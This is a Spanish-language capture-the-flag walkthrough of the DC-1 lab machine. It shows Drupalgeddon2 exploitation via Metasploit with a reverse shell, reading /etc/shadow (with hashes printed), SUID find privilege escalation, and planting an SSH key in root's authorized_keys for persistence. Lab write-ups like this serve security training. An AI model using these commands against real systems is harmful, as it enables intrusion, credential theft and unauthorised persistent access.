Listamos los servicios activos en la maquina:

	root@kali:~# nmap -p- 172.31.255.114
	Starting Nmap 7.70SVN ( https://nmap.org ) at 2019-03-05 21:29 CET
	Nmap scan report for 172.31.255.114
	Host is up (0.00011s latency).
	Not shown: 65531 closed ports
	PORT      STATE SERVICE
	22/tcp    open  ssh
	80/tcp    open  http
	111/tcp   open  rpcbind
	47027/tcp open  unknown
	MAC Address: 08:00:27:AA:94:9F (Oracle VirtualBox virtual NIC)

	Nmap done: 1 IP address (1 host up) scanned in 4.95 seconds

	root@kali:~# nmap -A 172.31.255.114
	Starting Nmap 7.70SVN ( https://nmap.org ) at 2019-03-05 21:29 CET
	Nmap scan report for 172.31.255.114
	Host is up (0.00053s latency).
	Not shown: 997 closed ports
	PORT    STATE SERVICE VERSION
	22/tcp  open  ssh     OpenSSH 6.0p1 Debian 4+deb7u7 (protocol 2.0)
	80/tcp  open  http    Apache httpd 2.2.22 ((Debian))
	|_http-generator: Drupal 7 (http://drupal.org)
	| http-robots.txt: 36 disallowed entries (15 shown)
	| /includes/ /misc/ /modules/ /profiles/ /scripts/ 
	| /themes/ /CHANGELOG.txt /cron.php /INSTALL.mysql.txt 
	| /INSTALL.pgsql.txt /INSTALL.sqlite.txt /install.php /INSTALL.txt 
	|_/LICENSE.txt /MAINTAINERS.txt
	|_http-server-header: Apache/2.2.22 (Debian)
	|_http-title: Welcome to Drupal Site | Drupal Site
	111/tcp open  rpcbind 2-4 (RPC #100000)
	| rpcinfo: 
	|   program version   port/proto  service
	|   100000  2,3,4        111/tcp  rpcbind
	|   100000  2,3,4        111/udp  rpcbind
	|   100024  1          47027/tcp  status
	|_  100024  1          60713/udp  status
	MAC Address: 08:00:27:AA:94:9F (Oracle VirtualBox virtual NIC)
	Device type: general purpose
	Running: Linux 3.X
	OS CPE: cpe:/o:linux:linux_kernel:3
	OS details: Linux 3.2 - 3.10, Linux 3.2 - 3.16
	Network Distance: 1 hop
	Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

	TRACEROUTE
	HOP RTT     ADDRESS
	1   0.54 ms 172.31.255.114

	OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
	Nmap done: 1 IP address (1 host up) scanned in 13.39 seconds

Lanzamos un primer escaneo con nikto:

	root@kali:~# nikto -C all --host 172.31.255.114
	- Nikto v2.1.6
	---------------------------------------------------------------------------
	+ Target IP:          172.31.255.114
	+ Target Hostname:    172.31.255.114
	+ Target Port:        80
	+ Start Time:         2019-03-05 21:30:07 (GMT1)
	---------------------------------------------------------------------------
	+ Server: Apache/2.2.22 (Debian)
	+ Retrieved x-powered-by header: PHP/5.4.45-0+deb7u14
	+ The anti-clickjacking X-Frame-Options header is not present.
	+ The X-XSS-Protection header is not defined. This header can hint to the user agent to protect against some forms of XSS
	+ Uncommon header 'x-generator' found, with contents: Drupal 7 (http://drupal.org)
	+ The X-Content-Type-Options header is not set. This could allow the user agent to render the content of the site in a different fashion to the MIME type
	+ Server leaks inodes via ETags, header found with file /robots.txt, inode: 152289, size: 1561, mtime: Wed Nov 20 21:45:59 2013
	+ Entry '/INSTALL.mysql.txt' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/INSTALL.pgsql.txt' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/INSTALL.sqlite.txt' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/install.php' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/LICENSE.txt' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/MAINTAINERS.txt' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/UPGRADE.txt' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/xmlrpc.php' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/filter/tips/' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/user/register/' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/user/password/' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/user/login/' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/?q=filter/tips/' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/?q=user/password/' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/?q=user/register/' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ Entry '/?q=user/login/' in robots.txt returned a non-forbidden or redirect HTTP code (200)
	+ "robots.txt" contains 36 entries which should be manually viewed.
	+ Apache/2.2.22 appears to be outdated (current is at least Apache/2.4.12). Apache 2.0.65 (final release) and 2.2.29 are also current.
	+ Web Server returns a valid response with junk HTTP methods, this may cause false positives.
	+ DEBUG HTTP verb may show server debugging information. See http://msdn.microsoft.com/en-us/library/e8z01xdh%28VS.80%29.aspx for details.


Si accedemos vía web encontramos un drupal, escaneamos con droopescan y vemos que es una versión deprecated:

	root@kali:/usr/local/src/Osmedeus# droopescan scan drupal -u http://172.31.255.114 -t 32             
	[+] Themes found:                                                               
	    seven http://172.31.255.114/themes/seven/                                                                                                              
	    garland http://172.31.255.114/themes/garland/                                                                                                          
		                                                                                                                                                   
	[+] Possible interesting urls found:                                                                                                                       
	    Default admin - http://172.31.255.114/user/login

	[+] Possible version(s):
	    7.22
	    7.23
	    7.24
	    7.25
	    7.26

	[+] Plugins found:
	    ctools http://172.31.255.114/sites/all/modules/ctools/
		http://172.31.255.114/sites/all/modules/ctools/LICENSE.txt
		http://172.31.255.114/sites/all/modules/ctools/API.txt
	    views http://172.31.255.114/sites/all/modules/views/
		http://172.31.255.114/sites/all/modules/views/README.txt
		http://172.31.255.114/sites/all/modules/views/LICENSE.txt
	    image http://172.31.255.114/modules/image/
	    profile http://172.31.255.114/modules/profile/
	    php http://172.31.255.114/modules/php/

	[+] Scan finished (0:07:29.656284 elapsed)

Con searchsploit buscamos un posible exploit:

	root@kali:~# searchsploit drupal | grep 7.
	Drupal 4.7 - 'Attachment mod_mime' Remote Command Execution                                                       | exploits/php/webapps/1821.php
	Drupal 4.x - URL-Encoded Input HTML Injection                                                                     | exploits/php/webapps/27020.txt
	Drupal 7.0 < 7.31 - 'Drupalgeddon' SQL Injection (Add Admin User)                                                 | exploits/php/webapps/34992.py
	Drupal 7.0 < 7.31 - 'Drupalgeddon' SQL Injection (Admin Session)                                                  | exploits/php/webapps/44355.php
	Drupal 7.0 < 7.31 - 'Drupalgeddon' SQL Injection (PoC) (Reset Password) (1)                                       | exploits/php/webapps/34984.py
	Drupal 7.0 < 7.31 - 'Drupalgeddon' SQL Injection (PoC) (Reset Password) (2)                                       | exploits/php/webapps/34993.php
	Drupal 7.0 < 7.31 - 'Drupalgeddon' SQL Injection (Remote Code Execution)                                          | exploits/php/webapps/35150.php
	Drupal 7.12 - Multiple Vulnerabilities                                                                            | exploits/php/webapps/18564.txt
	Drupal 7.x Module Services - Remote Code Execution                                                                | exploits/php/webapps/41564.php
	Drupal < 4.7.6 - Post Comments Remote Command Execution                                                           | exploits/php/webapps/3313.pl
	Drupal < 5.22/6.16 - Multiple Vulnerabilities                                                                     | exploits/php/webapps/33706.txt
	Drupal < 7.34 - Denial of Service                                                                                 | exploits/php/dos/35415.txt
	Drupal < 7.58 - 'Drupalgeddon3' (Authenticated) Remote Code (Metasploit)                                          | exploits/php/webapps/44557.rb
	Drupal < 7.58 - 'Drupalgeddon3' (Authenticated) Remote Code Execution (PoC)                                       | exploits/php/webapps/44542.txt
	Drupal < 7.58 / < 8.3.9 / < 8.4.6 / < 8.5.1 - 'Drupalgeddon2' Remote Code Execution                               | exploits/php/webapps/44449.rb
	Drupal Module CKEditor < 4.1WYSIWYG (Drupal 6.x/7.x) - Persistent Cross-Site Scripting                            | exploits/php/webapps/25493.txt
	Drupal Module Coder < 7.x-1.3/7.x-2.6 - Remote Code Execution                                                     | exploits/php/remote/40144.php
	Drupal Module Cumulus 5.x-1.1/6.x-1.4 - 'tagcloud' Cross-Site Scripting                                           | exploits/php/webapps/35397.txt
	Drupal Module Drag & Drop Gallery 6.x-1.5 - 'upload.php' Arbitrary File Upload                                    | exploits/php/webapps/37453.php
	Drupal Module Embedded Media Field/Media 6.x : Video Flotsam/Media: Audio Flotsam - Multiple Vulnerabilities      | exploits/php/webapps/35072.txt
	Drupal Module RESTWS 7.x - PHP Remote Code Execution (Metasploit)                                                 | exploits/php/remote/40130.rb
	Drupal avatar_uploader v7.x-1.0-beta8 - Arbitrary File Disclosure                                                 | exploits/php/webapps/44501.txt

Lo ejecutamos con metasploit:

	msfconsole
	use exploit/unix/webapp/drupal_drupalgeddon2
	set RHOST 172.31.255.114
	set TARGET 0

Lanzamos el exploit:

	exploit
	[*] Started reverse TCP handler on 172.31.255.129:4444 
	[*] Drupal 7 targeted at http://172.31.255.114/
	[-] Could not determine Drupal patch level
	[*] Sending stage (38247 bytes) to 172.31.255.114
	[*] Meterpreter session 1 opened (172.31.255.129:4444 -> 172.31.255.114:51867) at 2019-03-05 22:00:36 +0100

	meterpreter > shell
	Process 3659 created.
	Channel 0 created.

Abrimos una shell:

	python -c 'import pty;pty.spawn("/bin/bash")'
	www-data@DC-1:/var/www$ 


Listamos los servicios que se encuentran activos:

	www-data@DC-1:/var/www$ netstat -nltp
	netstat -nltp
	(Not all processes could be identified, non-owned process info
	 will not be shown, you would have to be root to see it all.)
	Active Internet connections (only servers)
	Proto Recv-Q Send-Q Local Address           Foreign Address         State       PID/Program name
	tcp        0      0 0.0.0.0:22              0.0.0.0:*               LISTEN      -               
	tcp        0      0 127.0.0.1:25            0.0.0.0:*               LISTEN      -               
	tcp        0      0 127.0.0.1:3306          0.0.0.0:*               LISTEN      -               
	tcp        0      0 0.0.0.0:111             0.0.0.0:*               LISTEN      -               
	tcp        0      0 0.0.0.0:47027           0.0.0.0:*               LISTEN      -               
	tcp6       0      0 :::22                   :::*                    LISTEN      -               
	tcp6       0      0 ::1:25                  :::*                    LISTEN      -               
	tcp6       0      0 :::33819                :::*                    LISTEN      -               
	tcp6       0      0 :::111                  :::*                    LISTEN      -               
	tcp6       0      0 :::80                   :::*                    LISTEN      -               


Listando los usuarios de sistema encontramos un usuario flag4:

	cat /etc/passwd
	root:x:0:0:root:/root:/bin/bash
	daemon:x:1:1:daemon:/usr/sbin:/bin/sh
	bin:x:2:2:bin:/bin:/bin/sh
	sys:x:3:3:sys:/dev:/bin/sh
	sync:x:4:65534:sync:/bin:/bin/sync
	games:x:5:60:games:/usr/games:/bin/sh
	man:x:6:12:man:/var/cache/man:/bin/sh
	lp:x:7:7:lp:/var/spool/lpd:/bin/sh
	mail:x:8:8:mail:/var/mail:/bin/sh
	news:x:9:9:news:/var/spool/news:/bin/sh
	uucp:x:10:10:uucp:/var/spool/uucp:/bin/sh
	proxy:x:13:13:proxy:/bin:/bin/sh
	www-data:x:33:33:www-data:/var/www:/bin/sh
	backup:x:34:34:backup:/var/backups:/bin/sh
	list:x:38:38:Mailing List Manager:/var/list:/bin/sh
	irc:x:39:39:ircd:/var/run/ircd:/bin/sh
	gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/bin/sh
	nobody:x:65534:65534:nobody:/nonexistent:/bin/sh
	libuuid:x:100:101::/var/lib/libuuid:/bin/sh
	Debian-exim:x:101:104::/var/spool/exim4:/bin/false
	statd:x:102:65534::/var/lib/nfs:/bin/false
	messagebus:x:103:107::/var/run/dbus:/bin/false
	sshd:x:104:65534::/var/run/sshd:/usr/sbin/nologin
	mysql:x:105:109:MySQL Server,,,:/nonexistent:/bin/false
	flag4:x:1001:1001:Flag4,,,:/home/flag4:/bin/bash

Encontramos la primera bandera:

	www-data@DC-1:/home/flag4$ cat flag4.txt 
	cat flag4.txt
	Can you use this same method to find or access the flag in root?

	Probably. But perhaps it's not that easy.  Or maybe it is?

Dentro del cron.d y del crontab no encontramos nada:

	www-data@DC-1:/home/flag4$ cat /etc/crontab
	cat /etc/crontab
	# /etc/crontab: system-wide crontab
	# Unlike any other crontab you don't have to run the `crontab'
	# command to install the new version when you edit this file
	# and files in /etc/cron.d. These files also have username fields,
	# that none of the other crontabs do.

	SHELL=/bin/sh
	PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin

	# m h dom mon dow user  command
	17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
	25 6    * * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.daily )
	47 6    * * 7   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.weekly )
	52 6    1 * *   root    test -x /usr/sbin/anacron || ( cd / && run-parts --report /etc/cron.monthly )
	#
	www-data@DC-1:/home/flag4$ ls -liath /etc/cron.d/
	ls -liath /etc/cron.d/
	total 16K
	   15 drwxr-xr-x 85 root root 4.0K Mar  6 07:07 ..
	 5841 drwxr-xr-x  2 root root 4.0K Feb 19 23:01 .
	32936 -rw-r--r--  1 root root  510 May 10  2018 php5
	 5842 -rw-r--r--  1 root root  102 Jul  4  2012 .placeholder

Buscamos ficheros con el SUID modificado:

	www-data@DC-1:/home/flag4$ find / -perm -u=s -type f 2>/dev/null

	find / -perm -u=s -type f 2>/dev/null

	/bin/mount
	/bin/ping
	/bin/su
	/bin/ping6
	/bin/umount
	/usr/bin/at
	/usr/bin/chsh
	/usr/bin/passwd
	/usr/bin/newgrp
	/usr/bin/chfn
	/usr/bin/gpasswd
	/usr/bin/procmail
	/usr/bin/find
	/usr/sbin/exim4
	/usr/lib/pt_chown
	/usr/lib/openssh/ssh-keysign
	/usr/lib/eject/dmcrypt-get-device
	/usr/lib/dbus-1.0/dbus-daemon-launch-helper
	/sbin/mount.nfs

Encontramos que el binario find tiene permisos de SUID:

	www-data@DC-1:/home/flag4$ ls -liath /usr/bin/find
	ls -liath /usr/bin/find
	2091 -rwsr-xr-x 1 root root 159K Jan  6  2012 /usr/bin/find

	www-data@DC-1:/home/flag4$ find /root 
	find /root 
	/root
	/root/.profile
	/root/.drush
	/root/.drush/drush.complete.sh
	/root/.drush/drush.prompt.sh
	/root/.drush/cache
	/root/.drush/cache/usage
	/root/.drush/cache/download
	/root/.drush/cache/download/https---updates.drupal.org-release-history-views-7.x
	/root/.drush/cache/download/https---ftp.drupal.org-files-projects-views-7.x-3.20.tar.gz
	/root/.drush/cache/download/https---updates.drupal.org-release-history-drupal-7.x
	/root/.drush/cache/download/https---ftp.drupal.org-files-projects-ctools-7.x-1.15.tar.gz
	/root/.drush/cache/download/https---updates.drupal.org-release-history-ctools-7.x
	/root/.drush/cache/download/https---ftp.drupal.org-files-projects-drupal-7.24.tar.gz
	/root/.drush/drushrc.php
	/root/.drush/drush.bashrc
	/root/thefinalflag.txt
	/root/.bash_history
	/root/.bashrc
	/root/.aptitude
	/root/.aptitude/config

Utilizamos el parámetro -exec de fin para mostrar el contenido de la bandera:

	$ find /root/thefinalflag.txt -exec cat {} \;
	find /root/thefinalflag.txt -exec cat {} \;
	../.bash_logout./.profile./flag4.txt./.bash_history./.bashrcwww-data@DC-1:/var/www$ 

También podemos leer el shadow:

	find /etc/shadow -exec cat {} \;
root:$6$rhe3rFqk$NwHzwJ4H7abOFOM67.Avwl3j8c05rDVPqTIvWg8k3yWe99pivz/96.K7IqPlbBCmzpokVmn13ZhVyQGrQ4phd/:17955:0:99999:7:::
	daemon:*:17946:0:99999:7:::
	bin:*:17946:0:99999:7:::
	sys:*:17946:0:99999:7:::
	sync:*:17946:0:99999:7:::
	games:*:17946:0:99999:7:::
	man:*:17946:0:99999:7:::
	lp:*:17946:0:99999:7:::
	mail:*:17946:0:99999:7:::
	news:*:17946:0:99999:7:::
	uucp:*:17946:0:99999:7:::
	proxy:*:17946:0:99999:7:::
	www-data:*:17946:0:99999:7:::
	backup:*:17946:0:99999:7:::
	list:*:17946:0:99999:7:::
	irc:*:17946:0:99999:7:::
	gnats:*:17946:0:99999:7:::
	nobody:*:17946:0:99999:7:::
	libuuid:!:17946:0:99999:7:::
	Debian-exim:!:17946:0:99999:7:::
	statd:*:17946:0:99999:7:::
	messagebus:*:17946:0:99999:7:::
	sshd:*:17946:0:99999:7:::
	mysql:!:17946:0:99999:7:::
	flag4:$6$Nk47pS8q$vTXHYXBFqOoZERNGFThbnZfi5LN0ucGZe05VMtMuIFyqYzY/eVbPNMZ7lpfRVc0BYrQ0brAhJoEzoEWCKxVW80:17946:0:99999:7:::
	www-data@DC-1:/var/www$ 

Ahora vamos a utilizar find para copiar nuestra key ssh al root:

	www-data@DC-1:~$ find /root/ -name root -exec mkdir {}.ssh \;

Creamos un fichero temporal con nuestra key pública:

	www-data@DC-1:~$ echo 'ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDVJZeFL8s25vndmwu3tahDcRXLuRm3DCpSER0x10bK3SIa53CZ319n2h/vKOBHvELdTvxyWf4VOQUUydkF7SJSHzvMaT94TBMqcM2noOfe0DZiU6QefyQr22Nvop+AOaNd/EXjqBwIjMUQoNWPpPygJ3Vq3xzcU9+QSg1FexYrEo5gmDYMbH0zgaZlAWhHSdYhSWVGCjrc7s5tfESqtqwXb4K96Xb4lK2SfmVnWot0zOrndjE4ckUYcoWMogB22KCKltsBiwscpSy6dpOEJOFsDF1urWerUV4N0uU3POtNI7DE1m+aAp/FIMsd9du3puvS2adcBCBeh9FGDn3IYUmT root@kali' > /tmp/keypub

Ahora copiamos nuestra llave al authorized_keys:

	www-data@DC-1:~$ find /root/.ssh/ -name .ssh -exec cp /tmp/keypub {}authorized_keys \;

Cambiamos los permisos del archivo:

	www-data@DC-1:~$ find /root/.ssh/authorized_keys -exec chmod 600 {} \;

Ahora probamos a acceder via ssh:

	root@kali:~# ssh -i test2 root@172.31.255.114
	Linux DC-1 3.2.0-6-486 #1 Debian 3.2.102-1 i686

	The programs included with the Debian GNU/Linux system are free software;
	the exact distribution terms for each program are described in the
	individual files in /usr/share/doc/*/copyright.

	Debian GNU/Linux comes with ABSOLUTELY NO WARRANTY, to the extent
	permitted by applicable law.
	Last login: Wed Mar  6 09:05:35 2019 from 172.31.255.129
	root@DC-1:~# 


